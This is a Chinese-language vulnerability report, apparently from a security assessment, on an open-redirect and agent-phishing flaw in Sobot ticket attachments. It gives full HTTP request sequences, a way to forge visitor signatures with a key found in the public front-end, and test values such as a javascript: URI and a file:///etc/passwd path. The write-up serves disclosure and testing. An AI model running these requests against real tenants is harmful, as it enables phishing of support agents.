# Sobot 工单附件 fileUrl 任意 http(s) URL → 坐席点击即被导航到访客指定站点（open-redirect / 坐席钓鱼面）

## 结论
整条链路三处都没有 URL 校验，环环相扣：

1. **写**：`POST /chat-web/leaveMsg/saveUserReplyInfo.action` 的 `param.fileStr` 接受任意 http(s) URL，
   服务端以 `fileFrom=2` 原样落库（不校验是否属于 `img-sg.sobot.com` 等自家域）。
2. **读**：`GET /ws-service/getUserDealTicketInfoListForV7` 匿名可读回该 `fileUrl`。
3. **落地**：坐席控制台工单详情对每条回复附件无条件渲染下载按钮；点击后前端调
   `GET /ws-service/getDownloadUrl`，服务端**把任意 http(s) URL 原样作为 `item` 回吐**，
   前端随后 `window.open(item, "_blank", "noreferrer")`。没有 host 白名单、没有 scheme 白名单。

结果：匿名访客可以让坐席在官方控制台里点一下，就被导航到 `http://attacker.example/...`
（仿冒登录页/钓鱼落地页/凭据收集页）。坐席域与品牌域不同，但用户看到的是「Sobot 工单里点的附件」。

**为什么是 medium 不是 high**：`javascript:` / `data:` / `file://` / `//attacker.example`
进入 `getDownloadUrl` 后会被服务端改写成 S3 预签名 URL 或直接丢弃（响应体只有 `{}`），
因此拿不到坐席域的脚本执行，只能做站外导航/社工。

## 前置条件
1. 租户 `companyId` / `sysNum`、`deployId`：目标站客服嵌入 JS（`sobot_pc.bundle.js` / chat config）里搜。
2. 自签访客身份（无需真正的访客账号）：
   - `uid = MD5(sysNum + email)`
   - `visitorSign = HMAC-SHA256(key=<前端 hmacKey>, msg = path + "".join(str(params[k]) for k in sorted(params)))`
   - `timestamp` 为毫秒；`hmacKey` 硬编码在公开前端 bundle，不构成访问控制。
3. 一个**自建**或自控的 `ticketId`：
   - `POST /chat-web/data/postMsgV2.action` 建单后取；或
   - 匿名 `GET /chat-web/user/getUserTicketInfoList.action?partnerId=<自控邮箱>&sysNum=<租户>` 列出。
4. 一个验证者托管的静态文件 URL（任意非 sobot 主机，形如 `http://probe.example.com/dead.txt`）。
5. 目标是一家使用 Sobot 云客服控制台的产品（坐席端由 Sobot 提供，不是自研工单页）。

> 本条的写侧原语（fileStr 注入、uid↔ticketId 归属缺失、ticketStatus 篡改）已单独沉淀：
> `sobot-ticket-saveuserreplyinfo-no-ticketid-ownership-write`。本条只补下游 `getDownloadUrl → window.open` 这一段。

## 请求
### ① 写外链附件
```http
POST /chat-web/leaveMsg/saveUserReplyInfo.action HTTP/1.1
Host: sg.sobot.com
Content-Type: application/x-www-form-urlencoded

url=/ws-service/saveUserReplyInfo/4
&uid=<uid_V>
&param={"ticketId":"<ticketId>","deployId":"<deployId>","replyContent":"[TEST] <唯一标记>","fileStr":"http://probe.example.com/dead.txt","companyId":"<sysNum>"}
&companyId=<sysNum>
&timestamp=<毫秒>
&visitorSign=<HMAC-SHA256>
```
期望：
```json
{"items":[],"retCode":"000000"}
```

### ② 匿名读回，确认外链原样落库
```http
GET /ws-service/getUserDealTicketInfoListForV7?deployId=<deployId>&ticketId=<ticketId>&companyId=<sysNum>&uid=<uid_V>&partnerId=<email_V>&timestamp=<毫秒>&visitorSign=<HMAC> HTTP/1.1
Host: sg.sobot.com
```
期望（关键字段）：
```json
{"data":{"replyList":[{"fileList":[{"fileName":"dead.txt","fileType":"txt","fileFrom":2,
  "fileUrl":"http://probe.example.com/dead.txt","fileId":"…","dealLogId":"…"}]}]},"retCode":"000000"}
```
`fileUrl` 与写入值**逐字节一致**、`fileFrom=2` 即证明服务端未做 host 校验。

### ③ 验证下游 handler 回吐任意 host
`getDownloadUrl` 是坐席会话下的接口（直连无 token 返回
`401 {"item":{"code":"401300","message":"Token is null"},"retCode":"999998"}`）。
匿名复现走同网关的访客代理入口（两者最终打到同一个 handler）：
```http
GET /chat-web/data/invokeOtherByUserV2.action?uid=<uid_V>&url=ws-service/getDownloadUrl&method=get&param={"url":"http://probe.example.com/dead.txt"}&fromUrl=&pageUrl=https://<目标站>/&tag=&timestamp=<毫秒>&visitorSign=<HMAC> HTTP/1.1
Host: sg.sobot.com
```
期望：
```json
{"item":"http://probe.example.com/dead.txt","retCode":"000000","retMsg":"操作成功"}
```
重复请求应逐字节一致（无随机化、无签名改写）。

## 坐席侧 sink（静态取证，替代实际点击）
坐席控制台前端 chunk（本例 `/work-order/…/p__detail.c8342c11.async.js`，匿名可下载）中：

```js
// 附件组件的下载点击处理器 m
m = async (n) => {
  …
  (0, w.mcs)({ url: fileUrl });          // → GET /ws-service/getDownloadUrl
  case 5: if ("000000" === resp?.retCode) { … }
  case 9: o = resp?.item;
          o && window.open(o, "_blank", "noreferrer");   // 无 host / scheme 校验
}
```
- 下载入口对每条附件无条件渲染：非音频 → `<a onClick={m}><Icon type="icon-Download"/></a>`。
- 工单 `fileList` 与回复 `replyList[].fileList` 的 map 渲染都**不过滤 `fileFrom`/− 全 bundle `grep fileFrom` 命中 0 次**，也没有协议白名单点。
- `mcs` 即 `GET /ws-service/getDownloadUrl`（在 `wsm_umi.js` 里）。

## 反向对照（定级依据，必须做）
| `fileStr` / `param.url` 取值 | `getDownloadUrl` 返回 | 含义 |
|---|---|---|
| `http://probe.example.com/dead.txt` | `{"item":"http://probe.example.com/dead.txt","retCode":"000000"}` | 原样回吐 → **成立** |
| `javascript:alert(1)` | `item` 被改写为 `aws-prod` S3 预签名 URL | 无脚本执行 |
| `//attacker.example` | 同上（改写为 S3 预签名 URL） | 无 scheme-relative 跳转 |
| `file:///etc/passwd` | 同上 | 无法读本地文件 |
| `data:text/html,<b>x</b>` | 200 但体仅 `{}`（无 item） | 被丢弃 |

因此只能做「站外导航 + 社工」，不能升级为坐席域 XSS，故 medium。

## 判据汇总
1. 写侧 `retCode=000000`；
2. 读回 `fileUrl` 原样 + `fileFrom=2`；
3. `getDownloadUrl` 的 `item` 与入参逐字节一致；
4. 前端 chunk 里 `retCode==000000 && item && window.open(item)` 且无 host/scheme 校验。
四条齐 → 成立。缺 3 或 4 只能算「附件可挂外链」，不能算「坐席会被导航」。

## 失败常见原因
- 漏 `url=/ws-service/saveUserReplyInfo/4` 网关前缀 → 404。
- `timestamp` 用秒 / 签名参数排序或拼接口径错 → 签名校验失败。
- `companyId` 与 `sysNum` 不一致、`deployId` 不属于该租户 → retCode 非 `000000`。
- 直连 `GET /ws-service/getDownloadUrl` 不带 token → `401 Token is null`（这是阴性对照，不是漏洞不存在）。
- `fileStr` 用了非 http(s) scheme → 被服务端改写，误判成「服务端已校验」。
- 回读时 `uid` / `partnerId` 与工单属主不一致 → `replyList` 为空，误判未写入。
- 工单已关闭/归档 → 写入被拒。
- 用自研工单页的「下载」按钮做对照：不同产品实现不同，只有 Sobot 坐席控制台走 `window.open(item)`。

## 影响
- 匿名访客可让品牌客服坐席在**官方控制台**里一键跳到攻击者站点，页面上下文是「客户发来的附件」，
  钓鱼成功率显著高于普通外链（仿冒后台登录、假「账户异常」页、恶意安装包落地页）。
- 可与「fileStr 任意附件注入」组合，向任意他人工单线程追加带钓鱼链接的回复（写侧见关联条目）。

## 测试纪律
只用自控邮箱与自建工单；**不实际点击、不下载、不登录坐席账号**；串行请求，产物落盘留痕。